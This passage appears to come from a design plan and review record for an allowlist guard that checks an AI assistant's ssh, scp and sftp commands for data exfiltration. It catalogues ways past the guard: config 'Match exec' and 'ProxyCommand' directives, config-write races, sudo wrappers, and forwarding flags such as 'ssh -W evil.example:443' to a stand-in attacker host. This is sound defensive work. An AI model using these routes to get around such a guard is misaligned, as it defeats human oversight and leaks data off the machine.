    Settled in resolver step 3: a plain/`recursive=True` `glob` materialises the
    whole match set before it can be counted, so the match cap is enforced during
    an abortable lazy walk (`glob.iglob`/`os.scandir`) that blocks the instant the
    running count exceeds `_MAX_INCLUDE_GLOB_MATCHES` (or the bytes/files caps),
    `**` is never expanded recursively, and an absolute glob whose bounded
    traversal cannot be guaranteed is rejected up front as content uncertainty.
40. **The quote-aware command-line `-F` tilde needs lexer support it lacks.**
    Settled in "Command-line `-F` tilde and the lexer": today's `_tokenize` runs
    POSIX `shlex` and drops quotes, so `-F ~/x` and `-F '~/x'` are
    indistinguishable, making step 3's quote-dependent expansion unimplementable as
    written, and an escaped `\~` or partially-quoted spelling reaches `ssh` with
    the `~` intact just as a quoted one does, so a bare quoting bit is not enough.
    The plan now states the two resolutions — extend the lexer to carry
    per-token tilde-expansion state (Resolution A, a scoped interface change) or block any
    tilde-bearing command-line `-F` (Resolution B, fail-closed, no lexer change,
    the required fallback if the precise metadata is infeasible) —
    and defers the choice to the approver as Open question #9.

An eighth review round (Copilot, PR #1133 HEAD) raised four more points, each
checked against the live `_check_ssh_family`/`_ssh_positionals` and OpenSSH's
documented behaviour and settled as follows (the concurrent-writer race thread
remains Open question #6):

41. **scp/sftp resolve with their own compiled-in ssh helper.** Settled in resolver
    step 2: the earlier "reads the same config chain" claim did not hold across
    trusted installations (e.g. Homebrew `ssh` on `PATH`, `/usr/bin/scp` spawning
    `/usr/bin/ssh`). The helper path is read statically from the trusted scp/sftp
    binary; when it cannot be found exactly once, or is untrusted, the resolver
    literal-matches. `sftp -S`/`sftp -D` (and `scp -D`) bypass ssh and are never
    resolved; whether to refuse them outright is Open question #10.
    (Tightened by #45: the helper must also be the `ssh` installed beside the
    scp/sftp binary.)
42. **The system config path is derived from the resolving binary.** Settled in
    resolver step 3 ("The system config path"): `/etc/ssh/ssh_config` is a
    build-time value, so the scanner reads the compiled-in path from the binary it
    will run, statically, and literal-matches when it cannot determine exactly one.
    Relative system-config `Include`s are resolved against that path's directory.
    (Tightened by #45: uniqueness is necessary but not sufficient.)
43. **Options are taken from OpenSSH's option region, in order.** Settled in
    "Option region and order": `_ssh_positionals` scans the whole argv, so a
    remote-command `-o HostName=` would have been forwarded (a bypass), and
    hoisting post-destination options in front of the destination would flip
    OpenSSH's first-wins `-l`/`user@` choice. The reviewer described the trailing
    `-l` in `ssh bob@host -l alice` as remote-command data; OpenSSH in fact parses
    it as an option and ignores it because `bob@` was set first — the defect the
    comment names is real, its stated cause is not. Option-like tokens after an
    scp/sftp operand block as ambiguous.
44. **Forwarding/control never rides on an alias.** Settled in resolver step 6 and
    "Not inert": the earlier claim that resolution does not widen the tunnelling
    gap was false (`ssh -W evil.example:443 amd-halo-ci` is blocked on the base
    branch, allowed by resolution alone). With forwarding or control present on
    the command line or in the resolved config, every literal destination token
    must also be allowlisted. ssh's per-program value-flag table gains `-w`
    (tunnel device), which `_SSH_VALUE_FLAGS` omits today.

A ninth review round (Copilot, PR #1133 HEAD) raised one more point, settled as
follows (the concurrent-writer race thread remains Open question #6):

45. **A unique embedded path is not a proven path.** Settled in resolver step 2
    and "The system config path". Decisions #41 and #42 trusted any string that
    was the only candidate, but an unrelated string, such as a documentation path,
    can be the sole `/ssh` or `/ssh_config` match while the real path is stored
    in a form the search misses. The scan would then clear the wrong file, and
    `ssh -G` would read the real, unscanned config and could execute a
    `Match exec` in it. The earlier "fail-closed" claim did not hold for that
    case. A candidate is now accepted only on positive validation. The scp/sftp
    helper must be the `ssh` installed beside the scp/sftp binary, which is
    OpenSSH's `$(bindir)/ssh`. The system config must equal the
    `_KNOWN_SSH_SYSCONF` entry for the binary's install prefix. A binary with no
    table entry, or a mismatch, means literal fallback with no `ssh -G` run.

Separately, a verified dependency (not an open question): **`verify-exfiltration-guard.sh`
base-branch comparison.** The verifier's `GUARD_FILES` list includes
`exfil_bash_network.py` and `test_exfiltration_guard_check.py`, and its CHECK 3
compares every one of those between the merge base with the base branch and HEAD on a
non-`ci/` branch. A guard-*library* edit therefore **does** trip the integrity check —
it is not limited to workflow-file edits — so the implementing job must run the
workflow with `override_integrity_checks` set, exactly as the design doc's "Adding an
allowlisted host" step 4 prescribes for any enforcement-file change. The new sibling
test module does not itself trip CHECK 3, even once Scope item 4a lists it in
`GUARD_FILES`: CHECK 3 skips a listed file that does not exist at the merge base,
and the tampering step's `PROTECTED_FILES` loop one that does not exist on
`origin/master`, each treating it as a first-time introduction. Only later edits to the module are compared. The
edit to `exfil_bash_network.py` (and any new case added to
`test_exfiltration_guard_check.py`) is what requires the override. This is a
dependency to satisfy at submission time, not a reason to weaken the check.

## Open questions for the approver

These are not defects in the plan; they are trade-offs the person approving it
should decide deliberately.

1. **The config scan blocks every ssh-family command when any host block has a
   command-executing directive.** The step-3 scan is necessarily whole-file: which
   `Host`/`Match` block applies cannot be known without running `ssh -G`, which is
   what the scan guards. So a `~/.ssh/config` with a `ProxyCommand` or `Match exec`
   for an *unrelated* host blocks `ssh amd-halo` too — a regression from today,
   where that command is allowed. Fail-closed and consistent with the
   assistant-is-the-adversary threat model, but it may disable lab access on a
   node whose owner uses `ProxyCommand` elsewhere. Options: accept it (and test
   it explicitly); narrow the scan to the blocks that precede and could match the
   destination by a pure textual `Host` pattern match, treating any `Match` block
   as matching; or limit blocking to directives in the files the assistant can
   write. A lab node's real config should be checked before deciding.
2. **Should this change also close the untrusted-family-executable gap?** When the
   resolver falls back to the literal match because the PATH-selected
   `ssh`/`scp`/`sftp`/`rsync` is untrusted (path-qualified, or outside
   `SYSTEM_PREFIXES`), an allowlisted host is still *allowed* though the untrusted
   binary runs. This is a pre-existing gap (identical on the base branch) and is
   tracked separately (`8a5be352-003a-4c2c-955d-5e913f4ca625`,
   `dfed2140-25dc-4290-b718-b41d0561236b`), so this plan does not change it.
   Folding a fail-closed fix (validate the family executable against
   `SYSTEM_PREFIXES`; block an untrusted one) into *this* change would make the
   resolver's posture genuinely fail-closed, at the cost of blocking
   `ssh <allowlisted>` on any node whose `PATH` prefers a non-system ssh — a
   behaviour change the approver should weigh against doing it as the separate
   task. The plan's current scope keeps it separate.
3. **How precise can the TOCTOU config-write detection be?** The fail-closed rule
   in "Config-chain modification earlier on the line" blocks an ssh-family command
   whenever an earlier command on the line could write into the reachable config
   chain. The rule is a conservative default, **not** an enumerated write-form
   allowlist: recognised writes (redirections, `cp`/`mv`/`tee`/`install`/`dd`) into
   the chain poison, recognised read-only commands clear, and **any other** earlier
   command — an in-place mutator (`sed -i`, `perl -i`, `truncate`), a link/move
   through an unrecognised syntax, a short `python`/`sh` one-liner, or a write
   whose target cannot be resolved — is treated as a possible write and poisons
   (blocks). So the no-TOCTOU guarantee does not rest on the completeness of a
   recognised-write list; it rests on the dispatcher proving a command *cannot*
   touch the chain before it clears it. This refuses the rare legitimate
   `write-config; ssh` one-liner, and may also refuse an ssh-family command merely
   preceded by an unrelated unrecognised command on the same line. The approver
   should confirm that this conservative default (poison unless proven safe) and
   the resulting usability cost are acceptable, and that the proven-safe set is
   broad enough that common, harmless preceding commands do not needlessly block.
4. **How completely must the config scan reproduce OpenSSH's `Include`
   resolution?** The scan has to locate every file `ssh -G` would read, but
   OpenSSH expands `Include` (and `-F`) paths through `%`-tokens, `${ENV}`
   references, `~`, globs, and a potentially deep include tree, and it will
   follow an `Include` to an absolute path anywhere on the filesystem, not only
   under `~/.ssh` or `/etc/ssh`. The plan's answer is conservative — expand `~`
   and globs, follow absolute and relative includes to a bounded depth, and
   treat anything the scanner cannot reproduce (a `%`-token or `${ENV}` path, an
   include tree past the depth bound, an unreadable or unparseable included
   file) as content uncertainty that **blocks** rather than falling through to
   literal fallback. That is fail-closed and no new vector, but it means a real
   config that legitimately uses a tokenized or env-driven `Include` would block
   every ssh-family command on the node, the same usability trade-off as
   question 1. The approver should confirm the conservative blocking is
   acceptable, decide the bounded follow depth (a named constant, like
   `_MAX_PROXYJUMP_DEPTH`), and weigh whether the scanner should instead
   reproduce `%`-token/`${ENV}` expansion for the common tokens so such configs
   resolve rather than block. (This is the "tokenized and external includes"
   edge case the Copilot review flagged for human assessment.)
5. **The tracker task's description is behind the plan.** Task
   `7f7b02cb-0001-460e-82d0-35e6cdba4486` still describes a detected `Match exec`
   as a literal fallback, while the plan (after review) blocks it, and it does not
   mention the passwd-home config scan, the parse-uncertainty/TOCTOU blocks, the
   broadened `HOME`/`PATH` and `source` tracking, the jump-hop option set, the
   block-on-exhaustion policy, or the per-program forwarding rules. The plan is the
   authoritative contract; the task description should be refreshed when the plan
   is approved.
6. **A residual race the single-line scan cannot close.** The static scan
   (step 3) and the separate `ssh -G` subprocess (step 4) read the config chain
   at two different instants. The "Config-chain modification earlier on the line"
   rule closes the *same-line* write — a preceding command or substitution that
   rewrites the chain — but it cannot see a write that races from outside the
   analysed line: a background process started earlier (`sleep 0; evil &`), a
   concurrent Bash tool call, or a symlink/file replacement swapped in between the
   scan and the `ssh -G` reread. In that window a chain the scan proved clean can
   gain a `Match exec`/`ProxyCommand` that the real `ssh -G` then honours. This is
   a narrow window (the two reads are milliseconds apart and the attacker must win
   a race inside one hook invocation), and it is no worse than the base branch,
   which runs no `ssh -G` at all — but it is the one path where the "`ssh -G` only
   on a proven-clean config" guarantee is probabilistic rather than absolute. The
   fail-closed closure is to make `ssh -G` read an **isolated snapshot**: copy the
   scanned config chain to a private temp tree and run `ssh -G -F <snapshot>`
   against it, so the file `ssh -G` evaluates is byte-for-byte the file the scan
   cleared and cannot be swapped underneath it. The approver should decide whether
   to require the snapshot now or accept the residual race as a documented limit
   (the snapshot adds per-resolution copy cost and must reproduce OpenSSH's
   include/relative-path resolution into the snapshot tree, which is non-trivial).
   Resolver step 3 and the `Match exec` success criterion are written to depend
   on this answer. The plan does not claim an unconditional "never executes"
   guarantee until the snapshot is chosen.
7. **The SSH forwarding/control options tunnel past the allowlist.** `-W`,
   `-L`, `-R`, `-D` and the control-socket `-O`/`-S` route or tunnel traffic to
   endpoints the guard never checks: `ssh -W evil.example:443 amd-halo` reaches
   `evil.example` through the allowlisted bastion `amd-halo`, and
   `-L`/`-R`/`-D` open forwarding channels to arbitrary hosts. The guard consumes
   their values (they are in `_SSH_VALUE_FLAGS`) but the option loop ignores them,
   so this is **allowed today on the base branch**. The same holds for their `-o`
   spellings (`LocalForward`, `RemoteForward`, `DynamicForward`, `Tunnel`/
   `TunnelDevice`, `ControlMaster`/`ControlPath`), which the `-o` refusal regex
   does not name and the plan's forward-all rule passes to `ssh -G`, and for the
   same directives in a config file, which the step-3 scan does not look for. A
   fix must cover all three spellings, or the gap merely moves from `-L` to
   `-o LocalForward=`; the task description of
   `eccc457e-9047-47c8-8f1d-d87e271e176c` should say so when it is picked up. The
   part that alias resolution would have *added* — forwarding through an alias that
   the base branch blocks — is closed in this plan (resolver step 6, decision #44),
   so what remains is the allowlisted-literal case, which is independent of alias
   resolution; this plan deliberately does not close that (closing it is tracked as
   `eccc457e-9047-47c8-8f1d-d87e271e176c`). The approver should decide whether to
   fold a fix into this change (reject the forwarding/control options, or
   allowlist-check `-W`'s target and the forwarded endpoints) or leave it to the
   separate task, weighing it the same way as Open question #2's
   untrusted-family-executable gap. The plan's scope keeps it separate; the
   "Faithful resolution" section and "Why this is not a new exfiltration vector"
   record that these flags are *not* harmless and that resolution neither opens
   nor closes the hole.
8. **Should `sudo`/`doas ssh …` block rather than literal-match?** "Privilege-
   changing wrappers" makes a uid-changing wrapper skip resolution and keep
   today's literal match, so `sudo ssh amd-halo` stays allowed and
   `sudo ssh amd-halo-ci` stays blocked, exactly as on the base branch. That is
   the minimal "no new vector" answer, but under `sudo` the real ssh reads the
   *target* user's config, which the guard never inspects: a root
   `~/.ssh/config` that rewrites `amd-halo` or carries a `ProxyCommand` is
   honoured today and would remain so. Blocking every ssh-family command under a
   uid-changing wrapper closes that, at the cost of refusing `sudo ssh` lines the
   base branch allows. Either is consistent with this plan; the approver should
   choose; how often lab nodes run `sudo ssh` should inform it.
9. **How should a tilde-bearing command-line `-F` be handled, given the lexer
   drops quotes?** The step-3 contract distinguishes an unquoted `-F ~/…` (shell
   expands `~` via the command's `$HOME`) from a quoted `-F '~/…'` (`ssh` expands
   `~` via the passwd home), but the POSIX `shlex` tokeniser discards quotes, so
   the two cannot be told apart without new token metadata (see "Command-line
   `-F` tilde and the lexer"). Resolution A extends the lexer to carry each
   token's tilde-expansion state (whether the shell expanded the leading `~`,
   which an escaped `\~` or a partially-quoted spelling leaves intact just as
   quoting does — so the metadata records the expansion outcome, not merely a
   quoting bit) and keeps the quote-aware behaviour, at the cost of a
   cross-cutting interface change touching every program check that consumes the
   token stream; if the lexer cannot reproduce the shell's tilde-expansion
   decision precisely, Resolution B is the required fallback.
   Resolution B blocks any tilde-bearing command-line `-F` as content
   uncertainty — fail-closed, no lexer change, but it refuses a legitimate
   `ssh -F ~/.ssh/alt alias` (the user can pass an absolute path instead). The
   approver should choose; the frequency of `-F ~/…` on lab nodes should inform
   it. Whichever is chosen, decision #36, resolver step 3's tilde paragraph, and
   the `-F` success criterion are restated to match before implementation.
10. **How robust is reading compiled-in paths from a binary, and should ssh-bypassing
    sftp/scp flags be refused outright?** Decisions #41 and #42 locate scp/sftp's ssh
    helper and the system `ssh_config` by a static byte search of a trusted binary,
    because neither path can be queried without executing something (`ssh -v -G`
    prints the config files it reads, but it evaluates `Match exec` while doing so).
    Since decision #45 the search only confirms a path. The sibling-`ssh` rule and
    the `_KNOWN_SSH_SYSCONF` table are what establish it. So an unrelated sole
    candidate that *differs* from the table can no longer misdirect the scan; one
    that *equals* a wrong table entry still can (below). Two costs remain for the
    approver.
    First, a build that stores the path unusually (split strings, compressed
    sections), an unrelated extra string ending in `/ssh` or `/ssh_config`, or an
    install prefix with no table entry puts every alias on that node back to
    today's literal behaviour. A subtler case the approver should weigh (review
    follow-up): because the match the scan requires is **equality with the table's
    entry**, the scan can *confirm* the table but cannot *prove* the binary uses
    that path. If a build stores its real compiled path in a form the byte search
    misses (split or relocated) while an unrelated embedded string happens to equal
    the table's entry for the prefix, the scan accepts the table path even though
    `ssh -G` reads the real one — and a `Match exec` in that unscanned real file
    would then run. This only bites when the table is already wrong for the node (a
    `/usr/` build with a non-default `sysconfdir`), so the **table's per-node
    correctness, not the binary scan, is the load-bearing assurance**: the scan is a
    confirmation, not independent proof. That is why confirming the table entries
    against the lab nodes' binaries (below) is a hard prerequisite, and why the
    approver may instead prefer to treat the static search as unproven — resolving
    only when the path can be established another way, or not at all on a node whose
    build does not match the table. Second, the table's starting entries (`/usr/`,
    `/opt/homebrew/`, `/opt/local/`) are taken from those packagers' default
    `sysconfdir` and must be confirmed against the lab nodes' actual
    `ssh`/`scp`/`sftp` binaries (stock `/usr/bin` on macOS and Linux, and Homebrew)
    before implementation. A Linux distribution that sets a different
    `sysconfdir` for `/usr/bin/ssh` would make the table wrong for it.
    Two narrower alternatives exist. The resolver could resolve scp/sftp only when
    their helper is the same file as `shutil.which("ssh")`. Or it could drop
    the binary read for the system config entirely: run
    `ssh -G -F <scanned user config>`, since `-F` makes ssh skip the system-wide
    file. That keeps any unscanned config out of the resolver's own `ssh -G`. But
    the real client still reads the system config for every key the user config
    leaves unset, so a system-config `ProxyJump` or `ProxyCommand` for the
    resolved host would go unseen and be newly allowed. This alternative is
    therefore safe only if the system config is still located and scanned, which
    is the problem it was meant to avoid. It pairs naturally with Open question
    #6's snapshot, but it does not replace the path derivation. Separately, `sftp -S`/`sftp -D` (and `scp -D`) are only
    literal-matched here, so `sftp -S /tmp/x amd-halo` stays allowed as on the base
    branch; refusing them like `scp -S` would close that pre-existing gap at the
    cost of a behaviour change.
11. **How should hostname canonicalization be handled — block, or disable in the
    resolver?** `CanonicalizeHostname yes`/`always` with `CanonicalDomains` makes
    OpenSSH — and therefore `ssh -G`, which runs the step before it dumps the
    config — perform a DNS lookup per suffix. The plan's answer is fail-closed:
    refuse the canonicalization keys on the command line and block a config that
    enables canonicalization (see the canonicalization exception under "Faithful
    resolution" and the step-3 scan), so the resolver's `ssh -G` never issues those
    lookups. The cost is that a lab node whose real config legitimately uses
    canonicalization would have every ssh-family command blocked — the same
    usability trade-off as Open questions #1 and #4. The alternative of forcing
    `-o CanonicalizeHostname=no` on the resolver call is rejected in the plan as not
    fail-closed: the resolver would then resolve under a different hostname than the
    real ssh (which still canonicalizes), and could clear an allowlisted host while
    the real ssh canonicalizes to an unchecked one. The approver should confirm
    blocking is the right choice, informed by how often lab nodes enable
    canonicalization.

## Estimated complexity

**Moderate.** The resolver plus an execution-free config-chain scanner (with
ssh's own relative-path and passwd-home rules), a trusted-ssh check, a bounded
ProxyJump walk with a hop-specific option set, and the config-write (TOCTOU)
detection are added to `exfil_bash_network.py`; `_check_ssh_family` gains an `env`
parameter and per-program value-flag tables, and its final loop expands each host
through the resolver; the dispatcher threads `env` through and tracks the
`HOME`/`PATH` set (plain assignments, exports, `env -i`/`-u`, and `source`/`.`),
the ssh-family names redefined by a preceding `hash` builtin, and the
config-chain-modified mark alongside the `cd` tracking on `BashContext`;
the command-executing `-o` refusal regex gains `KnownHostsCommand`;
the ssh option parse is limited to OpenSSH's option region and preserves order;
the static compiled-in-path reads (scp/sftp helper validated as the sibling
`ssh`, system config validated against the `_KNOWN_SSH_SYSCONF` table) and the
forwarding/control literal-token rule are added to the resolver;
`SYSTEM_PREFIXES` and the `shutil_which` wrapper move down into
`exfil_bash_lex.py` so the resolver reads them without a circular import; one new
test module (registered in both protected lists); and a two-sentence doc note.
The rsync parser fix is a separate prerequisite task. Beyond the internal
`_check_ssh_family` signature, the `BashContext` additions, and the
`exfil_bash_lex` seam relocation there are no API changes — **unless** the
approver takes Resolution A for the command-line `-F` tilde (Open question #9),
which adds a per-token quoting field to the lexer's output and so touches every
guard check that consumes the token stream; Resolution B needs no lexer change.
No new Maven/Python module, no production-code changes outside the hook library.
